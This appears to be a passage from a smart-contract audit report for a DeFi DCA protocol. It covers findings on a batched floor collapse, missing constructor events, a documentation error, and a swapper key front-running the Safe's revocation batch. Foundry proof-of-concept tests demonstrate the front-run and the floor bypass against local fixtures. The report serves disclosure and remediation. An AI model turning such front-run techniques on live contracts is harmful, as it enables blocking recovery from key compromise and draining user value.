**test/poc/FloorWallOneTransaction.t.sol**

```solidity
// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.36;

import {DcaDappTest} from "../unit/DcaDappTest.t.sol";
import {IPurchaseUniswap} from "../../src/interfaces/IPurchaseUniswap.sol";
import {Ownable2Step} from "@openzeppelin/contracts/access/Ownable2Step.sol";

/// Stand-in for a Safe MultiSend: one owner transaction, two calls.
contract BatchOwner {
    function accept(address h) external {
        Ownable2Step(h).acceptOwnership();
    }

    function collapse(IPurchaseUniswap dex) external {
        dex.setAmountOutMinimumSafetyCheck(0);
        dex.setAmountOutMinimumPercent(0);
    }
}

/// @notice PurchaseUniswap.sol:354-356 says lowering the floor past the safety check "takes two transactions".
contract FloorWallOneTransactionTest is DcaDappTest {
    function setUp() public override {
        if (!isDexSwaps) vm.skip(true); // Dex lanes only (SWAP_TYPE=dexSwaps)
        super.setUp();
    }

    /// A contract owner (as a Safe is) lowers the wall and the floor to 0 in one transaction.
    function test_contractOwnerCollapsesFloorInOneTransaction() public {
        IPurchaseUniswap dex = IPurchaseUniswap(address(stablecoinHandler));
        BatchOwner safe = new BatchOwner();
        vm.prank(OWNER);
        Ownable2Step(address(stablecoinHandler)).transferOwnership(address(safe));
        safe.accept(address(stablecoinHandler));

        assertGt(dex.getAmountOutMinimumPercent(), 0);
        assertGt(dex.getAmountOutMinimumSafetyCheck(), 0);
        safe.collapse(dex); // a single transaction
        assertEq(dex.getAmountOutMinimumPercent(), 0, "floor is zero after one owner tx");
        assertEq(dex.getAmountOutMinimumSafetyCheck(), 0);
    }
}
```

## Recommendation

Change "takes two transactions" (and the same words at `src/interfaces/IPurchaseUniswap.sol#L125-L126`, out of scope) to "takes two calls, which one batched owner transaction can make". If the wall is meant to hold against a single Safe transaction, the contract needs a delay between lowering the safety check and lowering the floor, or a constant lower bound on the safety check.

## Team Response

Fixed.

Accepted. The current wording is inaccurate. Lowering the safety check and then the floor takes two calls, which a Safe can batch into one transaction. There is no delay between them. The safety check bounds one floor-setter call; it is not a transaction-wide or time-delayed governance restriction.

The implementation and interface NatSpec are corrected in `f530de4f` (PR #202). We then went further than the NatSpec fix: the owner can no longer take the floor below 95%. `7f853e75` and `fa838c6e` (PR #203) add a fixed bound, `MIN_AMOUNT_OUT_MINIMUM_PERCENT`, in place of the owner-set safety check, which is removed. The constructor and `setAmountOutMinimumPercent` accept only `[95%, 100%]`; the launch value is 97%. `setMocOracle` still replaces the floor's price source in one call; the NatSpec and `AUDIT_GUIDE.md` say so.

PR #206 (`8cf01e68`) changes the `IPurchaseUniswap` notice to "oracle floor". The fixed bound is intended: the owner cannot set the floor below 95% of the configured oracle's implied output, so Dex purchases stop while a pool pays less. Replacing the oracle still moves the reference price, as documented.

# [I-17] Constructors set nine configuration values without the events their setters emit

## Severity

Informational

## Location

`DcaManager.sol#L97-L110`, `PurchaseFees.sol#L39-L49`, `PurchaseUniswap.sol#L86-L121`

## Summary

`DcaManager`, `PurchaseFees` and `PurchaseUniswap` write nine configuration values in their constructors. Each value is later changed only through an owner setter that emits an event, but the constructors emit none of those events. The launch value of each setting is absent from the event log until the first setter call.

## Description

| Value | Constructor write | Setter | Setter event |
| --- | --- | --- | --- |
| `minPurchasePeriod` | `DcaManager.sol#L106` | `setMinPurchasePeriod` (`#L401-L409`) | `DcaManager__MinPurchasePeriodModified` |
| `maxSchedulesPerToken` | `DcaManager.sol#L107` | `setMaxSchedulesPerToken` (`#L412-L415`) | `DcaManager__MaxSchedulesPerTokenModified` |
| `feeCollector` | `PurchaseFees.sol#L45` | `setFeeCollector` (`#L78-L82`) | `PurchaseFees__FeeCollectorAddressSet` |
| `minFeeRate`, `maxFeeRate`, `feePurchaseLowerBound` | `PurchaseFees.sol#L46-L48` | `setFeeRateParams` (`#L56-L75`) | `PurchaseFees__MinFeeRateSet`, `__MaxFeeRateSet`, `__PurchaseLowerBoundSet` |
| `mocOracle` | `PurchaseUniswap.sol#L98` | `setMocOracle` (`#L179-L185`) | `PurchaseUniswap__OracleUpdated` |
| `amountOutMinimumPercent` | `PurchaseUniswap.sol#L102` | `setAmountOutMinimumPercent` (`#L163-L167`) | `PurchaseUniswap__AmountOutMinimumPercentUpdated` |
| `amountOutMinimumSafetyCheck` | `PurchaseUniswap.sol#L103` | `setAmountOutMinimumSafetyCheck` (`#L170-L176`) | `PurchaseUniswap__AmountOutMinimumSafetyCheckUpdated` |

`PurchaseFees` and `PurchaseUniswap` are bases, so every deployed handler inherits the gap: `IdleDocHandlerMoc` and `LayerBankDocHandlerMoc` through `PurchaseMoc` → `PurchaseRbtc` → `PurchaseFees`, and `IdleHandlerDex` and `LayerBankHandlerDex` through `PurchaseUniswap` → `PurchaseRbtc` → `PurchaseFees`.

Two constructors already log what they write. `OperationsAdmin` emits `OperationsAdmin__RouteRegistered(0, false)` for route 0 (`OperationsAdmin.sol#L50-L53`) and states why: it "Emits `RouteRegistered` so indexers see the same class write as every later `registerRoute` call" (`OperationsAdmin.sol#L46-L48`). `PurchaseUniswap` installs its first path through `_setPurchasePath` and `_setPurchasePathAllowed` (`PurchaseUniswap.sol#L111-L112`), which emit `PurchaseUniswap__NewPathSet` and `PurchaseUniswap__PurchasePathAllowedSet` (`#L304`, `#L323`); R52 also records that the constructor emits both path events (`docs/relaunch/R52-allowlisted-dex-path-failover.md#L118-L119`). The nine values here get no such event. `DeployFinal` (`script/`, out of scope) calls none of their setters after construction, so on the real deployment each value stays unlogged until governance first changes it.

The three fee settings cannot be logged after deployment without changing them: `setFeeRateParams` emits only for a field whose value changes (`PurchaseFees.sol#L63-L74`). The other six setters emit on any call today; I-02 asks that they reject an unchanged value, and with that change the launch value can no longer be put in the log by re-sending it.

The event NatSpec describes each one as an owner change ("Owner changed the per-token schedule cap", `IDcaManager.sol#L124`), and `AUDIT_GUIDE.md#L72-L85` lists the launch values from `script/Constants.sol`. This is not I-01 or I-02, which cover setters that log when nothing changes, nor I-26, which covers user create, delete and interest payouts, nor I-07, which covers the lending purchase clamp. This issue covers the constructor's write of owner configuration, where a value changes and nothing is logged.

## Impact

No funds move. An indexer or monitor that rebuilds configuration from events has no value for any of the nine settings from deployment until the first setter call, and has to read the getters or the creation calldata instead. For the Dex floor and oracle, that is the slippage bound a purchase runs under.

## Likelihood

Not applicable (observability).

## Proof of concept

Save `ConstructorConfigEvents.t.sol` (below) under `test/poc/` (it uses the repo's `DcaDappTest` fixture) and run:

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=none EXPECTED_LENDING_PROTOCOL=none STABLECOIN_TYPE=USDRIF \
  forge test --match-path test/poc/ConstructorConfigEvents.t.sol -vv
```

```text
[PASS] test_dcaManagerConstructorLogsNoPeriodOrCap() (gas: 6305982)
[PASS] test_dexHandlerConstructorLogsNoFeeOracleOrFloor() (gas: 4651111)
[PASS] test_mocHandlerConstructorLogsNoFeeSettings() (gas: 2482914)
Suite result: ok. 3 passed; 0 failed; 0 skipped
```

Each test deploys with `vm.recordLogs()`, reads stored values back through the getters, and asserts that the contract emitted none of the setter events. The same logs contain `RouteRegistered`, `NewPathSet` and `PurchasePathAllowedSet`, which shows the filter detects constructor events. The Dex test reports `[SKIP]` on MoC lanes.

**test/poc/ConstructorConfigEvents.t.sol**

```solidity
// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.36;

import {Vm} from "forge-std/Vm.sol";
import {DcaDappTest} from "../unit/DcaDappTest.t.sol";
import {DcaManager} from "../../src/DcaManager.sol";
import {OperationsAdmin} from "../../src/OperationsAdmin.sol";
import {IdleHandlerDex} from "../../src/idle/IdleHandlerDex.sol";
import {IdleDocHandlerMoc} from "../../src/idle/IdleDocHandlerMoc.sol";
import {IDcaManager} from "../../src/interfaces/IDcaManager.sol";
import {IOperationsAdmin} from "../../src/interfaces/IOperationsAdmin.sol";
import {IPurchaseFees} from "../../src/interfaces/IPurchaseFees.sol";
import {IPurchaseUniswap} from "../../src/interfaces/IPurchaseUniswap.sol";
import {IWRBTC} from "../../src/interfaces/IWRBTC.sol";
import {IUniswapV3SwapRouter} from "../../src/interfaces/IUniswapV3SwapRouter.sol";
import {ICoinPairPrice} from "../../src/interfaces/ICoinPairPrice.sol";
import {DexHelperConfig} from "../../script/DexHelperConfig.s.sol";
import {
    MIN_PURCHASE_PERIOD,
    MAX_SCHEDULES_PER_TOKEN,
    MIN_FEE_RATE,
    MAX_FEE_RATE_PRODUCTION,
    FEE_PURCHASE_LOWER_BOUND,
    DEFAULT_AMOUNT_OUT_MINIMUM_PERCENT,
    DEFAULT_AMOUNT_OUT_MINIMUM_SAFETY_CHECK
} from "../../script/Constants.sol";

/// @notice Each value below is written by a constructor and later only by a setter that emits an event. The
///         constructors emit none of those events, so the launch value of each setting never appears in the log.
contract ConstructorConfigEventsTest is DcaDappTest {
    function _count(Vm.Log[] memory logs, address emitter, bytes32 topic0) internal pure returns (uint256 n) {
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].emitter == emitter && logs[i].topics.length > 0 && logs[i].topics[0] == topic0) ++n;
        }
    }

    function _feeSettings() internal pure returns (IPurchaseFees.FeeSettings memory) {
        return IPurchaseFees.FeeSettings({
            minFeeRate: MIN_FEE_RATE, maxFeeRate: MAX_FEE_RATE_PRODUCTION, feePurchaseLowerBound: FEE_PURCHASE_LOWER_BOUND
        });
    }

    /// DcaManager stores minPurchasePeriod and maxSchedulesPerToken; their setters emit, the constructor does not.
    /// OperationsAdmin's constructor, by contrast, emits RouteRegistered for the route it writes.
    function test_dcaManagerConstructorLogsNoPeriodOrCap() public {
        vm.recordLogs();
        OperationsAdmin admin = new OperationsAdmin(OWNER);
        DcaManager manager = new DcaManager(address(admin), MIN_PURCHASE_PERIOD, MAX_SCHEDULES_PER_TOKEN, OWNER);
        Vm.Log[] memory logs = vm.getRecordedLogs();

        assertEq(manager.getMinPurchasePeriod(), MIN_PURCHASE_PERIOD, "period stored");
        assertEq(manager.getMaxSchedulesPerToken(), MAX_SCHEDULES_PER_TOKEN, "cap stored");
        assertEq(
            _count(logs, address(manager), IDcaManager.DcaManager__MinPurchasePeriodModified.selector),
            0,
            "no MinPurchasePeriodModified at deploy"
        );
        assertEq(
            _count(logs, address(manager), IDcaManager.DcaManager__MaxSchedulesPerTokenModified.selector),
            0,
            "no MaxSchedulesPerTokenModified at deploy"
        );
        assertEq(
            _count(logs, address(admin), IOperationsAdmin.OperationsAdmin__RouteRegistered.selector),
            1,
            "contrast: OperationsAdmin logs the route its constructor writes"
        );

        // The first log of the period is the first setter call, so an event-only reader has no value before it.
        vm.recordLogs();
        vm.prank(OWNER);
        manager.setMinPurchasePeriod(14 days);
        assertEq(
            _count(vm.getRecordedLogs(), address(manager), IDcaManager.DcaManager__MinPurchasePeriodModified.selector),
            1,
            "the setter logs it"
        );
    }

    /// A Dex handler stores the fee collector, three fee settings, the MoC oracle and both floor settings without
    /// their events. The path, written through _setPurchasePath / _setPurchasePathAllowed, is logged.
    function test_dexHandlerConstructorLogsNoFeeOracleOrFloor() public {
        if (!isDexSwaps) vm.skip(true); // needs the Dex lane's router, WRBTC and mock oracle
        DexHelperConfig.NetworkConfig memory cfg = dexHelperConfig.getActiveNetworkConfig();
        IPurchaseUniswap.UniswapSettings memory us = IPurchaseUniswap.UniswapSettings({
            wrbtc: IWRBTC(cfg.wrbtc),
            swapRouter: IUniswapV3SwapRouter(cfg.swapRouter),
            swapIntermediateTokens: cfg.swapIntermediateTokens,
            swapPoolFeeRates: cfg.swapPoolFeeRates,
            mocOracle: ICoinPairPrice(cfg.mocOracle)
        });

        vm.recordLogs();
        IdleHandlerDex h = new IdleHandlerDex(
            address(dcaManager),
            address(stablecoin),
            us,
            FEE_COLLECTOR,
            _feeSettings(),
            DEFAULT_AMOUNT_OUT_MINIMUM_PERCENT,
            DEFAULT_AMOUNT_OUT_MINIMUM_SAFETY_CHECK,
            OWNER
        );
        Vm.Log[] memory logs = vm.getRecordedLogs();
        address a = address(h);

        // Stored.
        assertEq(h.getFeeCollector(), FEE_COLLECTOR);
        assertEq(h.getFeeSettings().minFeeRate, MIN_FEE_RATE);
        assertEq(h.getFeeSettings().maxFeeRate, MAX_FEE_RATE_PRODUCTION);
        assertEq(h.getFeeSettings().feePurchaseLowerBound, FEE_PURCHASE_LOWER_BOUND);
        assertEq(address(h.getMocOracle()), cfg.mocOracle);
        assertEq(h.getAmountOutMinimumPercent(), DEFAULT_AMOUNT_OUT_MINIMUM_PERCENT);
        assertEq(h.getAmountOutMinimumSafetyCheck(), DEFAULT_AMOUNT_OUT_MINIMUM_SAFETY_CHECK);

        // Not logged.
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__FeeCollectorAddressSet.selector), 0, "collector");
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__MinFeeRateSet.selector), 0, "min fee rate");
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__MaxFeeRateSet.selector), 0, "max fee rate");
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__PurchaseLowerBoundSet.selector), 0, "lower bound");
        assertEq(_count(logs, a, IPurchaseUniswap.PurchaseUniswap__OracleUpdated.selector), 0, "oracle");
        assertEq(
            _count(logs, a, IPurchaseUniswap.PurchaseUniswap__AmountOutMinimumPercentUpdated.selector), 0, "floor"
        );
        assertEq(
            _count(logs, a, IPurchaseUniswap.PurchaseUniswap__AmountOutMinimumSafetyCheckUpdated.selector),
            0,
            "safety check"
        );

        // Logged: the constructor's path helpers emit.
        assertEq(_count(logs, a, IPurchaseUniswap.PurchaseUniswap__NewPathSet.selector), 1, "path logged");
        assertEq(_count(logs, a, IPurchaseUniswap.PurchaseUniswap__PurchasePathAllowedSet.selector), 1, "allow logged");
    }

    /// The MoC leaf goes through the same PurchaseFees constructor: collector and fee settings stored, not logged.
    function test_mocHandlerConstructorLogsNoFeeSettings() public {
        vm.recordLogs();
        IdleDocHandlerMoc h = new IdleDocHandlerMoc(
            address(dcaManager), address(stablecoin), FEE_COLLECTOR, makeAddr("mocProxy"), _feeSettings(), OWNER
        );
        Vm.Log[] memory logs = vm.getRecordedLogs();
        address a = address(h);

        assertEq(h.getFeeCollector(), FEE_COLLECTOR);
        assertEq(h.getFeeSettings().maxFeeRate, MAX_FEE_RATE_PRODUCTION);
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__FeeCollectorAddressSet.selector), 0, "collector");
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__MinFeeRateSet.selector), 0, "min fee rate");
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__MaxFeeRateSet.selector), 0, "max fee rate");
        assertEq(_count(logs, a, IPurchaseFees.PurchaseFees__PurchaseLowerBoundSet.selector), 0, "lower bound");
    }
}
```

## Recommendation

Emit the setter events from the constructors, as `OperationsAdmin` and the path helpers already do:

```solidity
// DcaManager constructor, after s_protocolSettings
emit DcaManager__MinPurchasePeriodModified(minPurchasePeriod);
emit DcaManager__MaxSchedulesPerTokenModified(maxSchedulesPerToken);

// PurchaseFees constructor, after the writes
emit PurchaseFees__FeeCollectorAddressSet(feeCollector);
emit PurchaseFees__MinFeeRateSet(feeSettings.minFeeRate);
emit PurchaseFees__MaxFeeRateSet(feeSettings.maxFeeRate);
emit PurchaseFees__PurchaseLowerBoundSet(feeSettings.feePurchaseLowerBound);

// PurchaseUniswap constructor, after the writes
emit PurchaseUniswap__OracleUpdated(address(0), address(uniswapSettings.mocOracle));
emit PurchaseUniswap__AmountOutMinimumPercentUpdated(0, amountOutMinimumPercent);
emit PurchaseUniswap__AmountOutMinimumSafetyCheckUpdated(0, amountOutMinimumSafetyCheck);
```

The emits run in the constructor, so deployed runtime size does not change. The interface event NatSpec ("Owner changed ...", `IDcaManager.sol#L124` and siblings, out of scope) would then need to say that each event is also emitted once at deployment.

## Team Response

Fixed.

Accepted as Informational. The values are available through getters, but the constructors do not emit the corresponding configuration events.

Fixed in `fc91d74b` (PR #200). The three constructors emit the setter events for their initial values, with a zero old value where the event has an old-value field, checked by `ConstructorConfigEventsTest`. The events are documented as recording initialization as well as later owner changes.

Later, PR #203 removed the safety-check setting and its event (see I-16), and PR #204 (`ac5782c8`) renamed the configuration events to `…Set`, which changes their signatures. Fields and indexing are unchanged.

# [I-18] Incorrect documentation states that deposits supply aTokens instead of DOC

## Severity

Informational

## Location

`LayerBankDocHandlerMoc.sol#L10`

## Description

The public contract documentation states that deposits supply aTokens, which may lead integrators to believe they must hold or approve aTokens.

The actual implementation supplies DOC, the underlying asset, to the LayerBank Pool. The Pool subsequently issues or increases the handler's aToken receipt-share balance.

The implementation does:

- Accept DOC as the user's deposit.
- Call i_pool.supply(address(i_stablecoin), ...), supplying DOC to LayerBank.
- Measure the increase in the handler's aToken scaled balance.
- Credit the resulting share balance to the user.

## Impact

The contract behavior is correct and this issue does not directly expose or lose funds.

However, inaccurate documentation may cause integrators to:

- Attempt to supply or approve aTokens instead of DOC.
- Incorrectly implement integration or operational logic.
- Misinterpret the contract's storage and accounting model.

## Recommendation

Update the notice to distinguish the underlying deposit asset from the receipt shares:

```solidity
@notice LayerBank-lent DOC + MoC: deposits supply DOC to LayerBank and credit the resulting aToken shares; buys redeem DOC for rBTC at Money on Chain.
```

## Team Response

Fixed.

Accepted. Deposits supply DOC to LayerBank and credit the resulting aToken shares. Users do not supply aTokens to this handler.

Fixed in `f530de4f` (PR #202). The `LayerBankDocHandlerMoc` notice now says deposits supply DOC and credit aToken shares.

# [I-19] `PurchasePathUnchanged` lets a swapper revert the Safe's swapper-revocation batch

## Severity

Informational

## Location

`PurchaseUniswap.sol#L141-L154`, `PurchaseUniswap.sol#L131-L133`, `CUTOVER_RUNBOOK.md#L175-L187`, `AUDIT_GUIDE.md#L132-L143`

Found in the mitigation review. The issue was introduced by `fc91d74b` (PR #200), the fix for I-02; line references are at `93d1faf7`.

## Summary

The fix for I-02 makes `setPurchasePath` revert when the requested path is already active, as I-02 recommended. It is the only setter in that fix whose compared value a non-owner can write: any allowlisted swapper may call `setPurchasePath`. On a Dex handler with two allowlisted paths, a swapper can therefore put the handler into the state that makes the owner's `setPurchasePath` call revert. If the Safe sends the runbook's compromised-swapper steps as one transaction, the compromised key front-runs it with one call, the batch reverts, and `revokeSwapper` does not land. At the audited commit `c53ca0e` the same front-run did not stop the batch.

## Description

`setPurchasePath` accepts the handler owner or a swapper, then rejects an unchanged path:

```solidity
// src/PurchaseUniswap.sol#L147-L153
if (msg.sender != owner()) {
    if (!IDcaManager(i_dcaManager).i_operationsAdmin().isSwapper(msg.sender)) {
        revert PurchaseUniswap__UnauthorizedPurchasePathSetter(msg.sender);
    }
}
if (keccak256(s_swapPath) == pathHash) revert PurchaseUniswap__PurchasePathUnchanged(pathHash);
_setPurchasePath(intermediateTokens, poolFeeRates, newPath);
```

`fc91d74b` added line 152. The other setters that commit changed and that remain at `93d1faf7` are `onlyOwner` and compare against storage that only the constructor and the same setter write (`PurchaseUniswap.sol#L157`, `#L168`, `PurchaseFees.sol#L82`, `DcaManager.sol#L405-L408`, `#L419`, `#L428`), so no other account can make them revert. `s_swapPath` is the exception: a swapper writes it.

The runbook's "Compromised swapper" section gives this order (`CUTOVER_RUNBOOK.md#L180-L183`):

1. `operationsAdmin.revokeSwapper(key)`.
2. If the active path on a Dex handler is not the preferred one, the handler owner or a remaining swapper calls `setPurchasePath` with the preferred allowlisted path.
3. The handler owner revokes obsolete paths with `setPurchasePathAllowed(..., false)`.

`AUDIT_GUIDE.md#L132-L143` describes the worst case for a leaked swapper key and says "`revokeSwapper` ends it", "before the Safe revokes the key".

One Safe owns `OperationsAdmin` and every handler (`CUTOVER_RUNBOOK.md#L130-L131`, `docs/relaunch/R52-allowlisted-dex-path-failover.md#L47`). BitChill confirmed in I-16 that two owner calls are something "a Safe can batch into one transaction", and an earlier review of this repository gives "send both calls in one Safe multisend" as the response to a swapper racing a path revocation. At `c53ca0e` a Safe that sent steps 1 to 3 as one transaction could not be stopped by the key. Step 2 wrote the path whatever its current value, and after step 2 the obsolete path was not active, so step 3 passed.

At `93d1faf7`, with A the preferred path and B a second allowlisted path the key has activated:

1. The Safe signs `[revokeSwapper(key), setPurchasePath(A), setPurchasePathAllowed(B, false)]`.
2. The key sees the pending transaction and calls `setPurchasePath(A)`.
3. The Safe's batch executes. `revokeSwapper` succeeds, `setPurchasePath(A)` reverts with `PurchasePathUnchanged`, and the batch reverts as a whole.
4. The key is still a swapper.

Dropping step 2 from the batch does not help. `[revokeSwapper(key), setPurchasePathAllowed(B, false)]` reverts with `CannotRevokeActivePurchasePath` while B is active (`PurchaseUniswap.sol#L131-L133`), and the key decides whether B is active. That check is unchanged from `c53ca0e` and is not what this issue reports: the runbook already says a live key "can front-run each `setPurchasePathAllowed(..., false)` by re-activating that path" (`CUTOVER_RUNBOOK.md#L177-L178`), and earlier reviews raised it. It is here only because it rules out dropping step 2. Whichever of the two batches the Safe signs, the key can put the handler into the state that reverts it. `revokeSwapper` sent as its own transaction cannot be reverted this way. The runbook lists it first but does not say to send it separately, and where BitChill needs two Safe calls kept apart it says so: "separate Safe execution", "do not combine the calls in one MultiSend" (`docs/relaunch/R51-per-batch-min-rbtc-out.md#L193-L196`).

PR #200 had to change one of the repo's own tests for this. At `c53ca0e`, `DexPathFailoverTest` had the handler owner set the path the swapper had just activated (`test/unit/DexPathFailoverTest.t.sol#L165-L178` at `c53ca0e`). PR #200 changed the test to switch back to the constructor path instead (`#L177-L183` at `93d1faf7`). `docs/relaunch/R123-kann-configuration.md#L67` records the mechanism ("re-sending the active path reverts, for the owner and for a swapper") and `PROPERTIES.md#L153` (SP-54) pins it, but neither R123, PR #200 nor the runbook says that a swapper can now make the owner's `setPurchasePath` call revert.

This is not L-06, which covers a swapper chaining protected windows. This issue is about the owner's revocation transaction reverting.

## Impact

No funds move. The revocation lands once the Safe signs and sends a different transaction, for example `revokeSwapper` alone. Until then the key keeps what `AUDIT_GUIDE.md#L132-L138` lists for a leaked key: it can chain protected windows, during which "users cannot pause or unpause, edit, delete, withdraw stablecoin or interest, or withdraw lending shares", and it can submit a zero caller minimum so that each due Dex schedule fills down to the oracle floor.

## Likelihood

Low. It needs a compromised or hostile swapper key, a second allowlisted path on the handler, and a Safe that batches the runbook steps. At launch each Dex handler has one allowlisted path (`AUDIT_GUIDE.md#L86-L87`), so this applies once governance allowlists a second one, the configuration that steps 2 and 3 of the runbook section are written for. The front-run is one call and needs no funds.

## Proof of concept

Save the file below as `test/poc/SwapperRevertsRecoveryBatch.t.sol` in `dca-contracts@93d1faf7` and run:

```solidity
FOUNDRY_PROFILE=ci SWAP_TYPE=dexSwaps LENDING_PROTOCOL=none EXPECTED_LENDING_PROTOCOL=none STABLECOIN_TYPE=USDT0 \
  forge test --match-path test/poc/SwapperRevertsRecoveryBatch.t.sol -vv
```

```text
[PASS] test_batchWithoutPathSwitchRevertsWhileSecondPathIsActive() (gas: 67004)
[PASS] test_compromisedSwapperRevertsItsOwnRevocationBatch() (gas: 103568)
Suite result: ok. 2 passed; 0 failed; 0 skipped
```

`AtomicOwner` executes its calls all-or-nothing, as a Safe MultiSend does. The first test listed is the two-call batch. The second is the three-call runbook batch with the front-run; it asserts that afterwards the key is still a swapper and path B is still allowlisted.

**test/poc/SwapperRevertsRecoveryBatch.t.sol**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {DcaDappTest} from "../unit/DcaDappTest.t.sol";
import {IPurchaseUniswap} from "src/interfaces/IPurchaseUniswap.sol";
import {IOperationsAdmin} from "src/interfaces/IOperationsAdmin.sol";
import {BitChillOwnable} from "src/BitChillOwnable.sol";
import "../Constants.sol";

/// @dev All-or-nothing executor: one failing call reverts every call, as in a Safe MultiSend.
contract AtomicOwner {
    error AtomicOwner__CallFailed(uint256 index, bytes returndata);

    function exec(address[] calldata targets, bytes[] calldata data) external {
        for (uint256 i; i < targets.length; ++i) {
            (bool ok, bytes memory ret) = targets[i].call(data[i]);
            if (!ok) revert AtomicOwner__CallFailed(i, ret);
        }
    }
}

contract SwapperRevertsRecoveryBatchTest is DcaDappTest {
    AtomicOwner internal safe;
    IPurchaseUniswap internal dex;

    address[] internal preferredMids;
    uint24[] internal preferredFees;
    address[] internal badMids;
    uint24[] internal badFees;
    bytes internal preferredPath;
    bytes internal badPath;

    function setUp() public override {
        if (!isDexSwaps) vm.skip(true);
        super.setUp();
        dex = IPurchaseUniswap(address(stablecoinHandler));

        // OperationsAdmin and the Dex handler are owned by one all-or-nothing executor.
        safe = new AtomicOwner();
        vm.startPrank(OWNER);
        BitChillOwnable(address(operationsAdmin)).transferOwnership(address(safe));
        BitChillOwnable(address(stablecoinHandler)).transferOwnership(address(safe));
        vm.stopPrank();
        address[] memory targets = new address[](2);
        bytes[] memory data = new bytes[](2);
        targets[0] = address(operationsAdmin);
        targets[1] = address(stablecoinHandler);
        data[0] = abi.encodeWithSignature("acceptOwnership()");
        data[1] = abi.encodeWithSignature("acceptOwnership()");
        safe.exec(targets, data);

        preferredMids = dexHelperConfig.getActiveNetworkConfig().swapIntermediateTokens;
        preferredFees = dexHelperConfig.getActiveNetworkConfig().swapPoolFeeRates;
        preferredPath = dex.getSwapPath();
        badMids.push(makeAddr("second-path-intermediate"));
        badFees.push(500);
        badFees.push(3000);

        // Governance allowlisted a second path earlier; the compromised key has activated it.
        _execOne(address(dex), abi.encodeCall(IPurchaseUniswap.setPurchasePathAllowed, (badMids, badFees, true)));
        vm.prank(SWAPPER);
        dex.setPurchasePath(badMids, badFees);
        badPath = dex.getSwapPath();
    }

    /// The runbook's three steps as one transaction, signed while the bad path is active.
    function test_compromisedSwapperRevertsItsOwnRevocationBatch() public {
        address[] memory targets = new address[](3);
        bytes[] memory data = new bytes[](3);
        targets[0] = address(operationsAdmin);
        data[0] = abi.encodeCall(IOperationsAdmin.revokeSwapper, (SWAPPER));
        targets[1] = address(dex);
        data[1] = abi.encodeCall(IPurchaseUniswap.setPurchasePath, (preferredMids, preferredFees));
        targets[2] = address(dex);
        data[2] = abi.encodeCall(IPurchaseUniswap.setPurchasePathAllowed, (badMids, badFees, false));

        // Front-run by the compromised key.
        vm.prank(SWAPPER);
        dex.setPurchasePath(preferredMids, preferredFees);

        vm.expectRevert(
            abi.encodeWithSelector(
                AtomicOwner.AtomicOwner__CallFailed.selector,
                1,
                abi.encodeWithSelector(
                    IPurchaseUniswap.PurchaseUniswap__PurchasePathUnchanged.selector, keccak256(preferredPath)
                )
            )
        );
        safe.exec(targets, data);

        // The recovery did not land.
        assertTrue(operationsAdmin.isSwapper(SWAPPER), "key is still a swapper");
        assertTrue(dex.isPurchasePathAllowed(keccak256(badPath)), "bad path is still allowlisted");
    }

    /// Without the path switch, the batch reverts while the key keeps the bad path active.
    function test_batchWithoutPathSwitchRevertsWhileSecondPathIsActive() public {
        address[] memory targets = new address[](2);
        bytes[] memory data = new bytes[](2);
        targets[0] = address(operationsAdmin);
        data[0] = abi.encodeCall(IOperationsAdmin.revokeSwapper, (SWAPPER));
        targets[1] = address(dex);
        data[1] = abi.encodeCall(IPurchaseUniswap.setPurchasePathAllowed, (badMids, badFees, false));

        vm.expectRevert(
            abi.encodeWithSelector(
                AtomicOwner.AtomicOwner__CallFailed.selector,
                1,
                abi.encodeWithSelector(
                    IPurchaseUniswap.PurchaseUniswap__CannotRevokeActivePurchasePath.selector, keccak256(badPath)
                )
            )
        );
        safe.exec(targets, data);

        assertTrue(operationsAdmin.isSwapper(SWAPPER), "key is still a swapper");
    }

    function _execOne(address target, bytes memory callData) private {
        address[] memory targets = new address[](1);
        bytes[] memory data = new bytes[](1);
        targets[0] = target;
        data[0] = callData;
        safe.exec(targets, data);
    }
}
```

Control at the audited commit. In a checkout of `c53ca0e`, the same file with the body of `test_compromisedSwapperRevertsItsOwnRevocationBatch` replaced by the version below passes: after the same front-run the batch lands, the key is revoked and path B is disallowed.

```text
[PASS] test_control_frontRunDoesNotStopRecoveryBatch() (gas: 183178)
```

Control test body for `c53ca0e`:

```solidity
    function test_control_frontRunDoesNotStopRecoveryBatch() public {
        address[] memory targets = new address[](3);
        bytes[] memory data = new bytes[](3);
        targets[0] = address(operationsAdmin);
        data[0] = abi.encodeCall(IOperationsAdmin.revokeSwapper, (SWAPPER));
        targets[1] = address(dex);
        data[1] = abi.encodeCall(IPurchaseUniswap.setPurchasePath, (preferredMids, preferredFees));
        targets[2] = address(dex);
        data[2] = abi.encodeCall(IPurchaseUniswap.setPurchasePathAllowed, (badMids, badFees, false));

        vm.prank(SWAPPER);
        dex.setPurchasePath(preferredMids, preferredFees);

        safe.exec(targets, data);

        assertFalse(operationsAdmin.isSwapper(SWAPPER), "key is revoked");
        assertFalse(dex.isPurchasePathAllowed(keccak256(badPath)), "bad path is disallowed");
    }
```

## Recommendation

Do not let a swapper-written value revert an owner call. Either return without writing or emitting when the owner re-sends the active path:

```diff
- if (keccak256(s_swapPath) == pathHash) revert PurchaseUniswap__PurchasePathUnchanged(pathHash);
+ if (keccak256(s_swapPath) == pathHash) {
+     if (msg.sender == owner()) return;
+     revert PurchaseUniswap__PurchasePathUnchanged(pathHash);
+ }
```

This changes what PR #200 tests and documents for the owner (`test/unit/UnchangedConfigurationTest.t.sol#L155-L157`, `test/fizz/Properties.sol#L2589`, `PROPERTIES.md#L153`, `src/interfaces/IPurchaseUniswap.sol#L113-L114`) and does not cover the two-call batch. Or keep the code and state in `CUTOVER_RUNBOOK.md` that `revokeSwapper` is sent as its own transaction, before any path call, which covers both.

## Team Response

Fixed.

The mechanics are correct, and the regression comes from our fix for I-02.

